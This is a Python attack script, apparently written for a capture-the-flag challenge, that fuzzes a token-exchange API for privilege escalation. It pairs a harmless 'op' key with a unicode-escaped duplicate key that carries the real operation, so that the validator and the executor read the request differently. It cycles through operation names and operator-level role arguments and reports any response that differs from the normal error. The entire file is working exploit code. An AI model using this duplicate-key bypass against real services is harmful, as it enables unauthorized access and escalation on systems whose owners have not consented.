#!/usr/bin/env python3
"""Exchange: try plaintext gateway-style {"op","args"} bodies using escaped-key bypass to reach exchange logic."""
import sys, json, time, base64, urllib.request, urllib.error
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def raw_post(js):
    r = urllib.request.Request(gw.BASE + "/api/token/exchange", data=js.encode(), method="POST",
                               headers={"content-type": "application/json", "user-agent": gw.UA})
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.status, resp.read()
    except urllib.error.HTTPError as e: return e.code, e.read()

def main():
    st,hd,b = gw.http_post_json("/api/session", {}); tok=json.loads(b)["guest_token"]
    time.sleep(0.6)
    G=json.dumps(tok)
    ARGS = {"guest_token":tok,"token":tok,"scope":"operator","role":"operator","typ":"operator",
            "type":"operator","channel":"oa","access":"oa","level":"oa","requested_role":"operator",
            "requested_type":"operator","audience":"operator"}
    ops=["exchange","token_exchange","exchange_token","issue","issue_token","mint","mint_token","sign",
         "upgrade","elevate","operator","operator_access","token","access","grant","session","handshake",
         "login","auth","refresh","promote","switch_channel"]
    n=0; hits=0
    for op in ops:
        # escaped-key dup: validator sees status, runner sees op
        pt='{"op":"status","\\u006fp":'+json.dumps(op)+',"args":'+json.dumps(ARGS)+'}'
        st,resp=raw_post(pt); n+=1
        ok=(st==400 and resp.strip()==b'{"error":"bad request"}')
        if not ok: hits+=1; print("DIFF", op, "=>", st, resp[:300], flush=True)
        time.sleep(0.45)
        # plus guest_token top-level next to op
        pt2='{"guest_token":'+G+',"op":"status","\\u006fp":'+json.dumps(op)+',"args":'+json.dumps(ARGS)+'}'
        st,resp=raw_post(pt2); n+=1
        ok=(st==400 and resp.strip()==b'{"error":"bad request"}')
        if not ok: hits+=1; print("DIFF2", op, "=>", st, resp[:300], flush=True)
        time.sleep(0.45)
        if n%20<2: print("progress", n, "hits", hits, flush=True)
    # plaintext canonical with allowed op but args carrying an "op" field
    for pg in [
        '{"args":'+json.dumps(ARGS)+',"op":"exchange"}',
        '{"args":'+json.dumps(ARGS)+',"op":"status"}',
        '{"args":'+json.dumps(dict(ARGS, op="exchange"))+',"op":"status"}',
    ]:
        st,resp=raw_post(pg); n+=1
        ok=(st==400 and resp.strip()==b'{"error":"bad request"}')
        print(("same " if ok else "DIFF "), pg[:90], "=>", st, resp[:200], flush=True)
        time.sleep(0.45)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
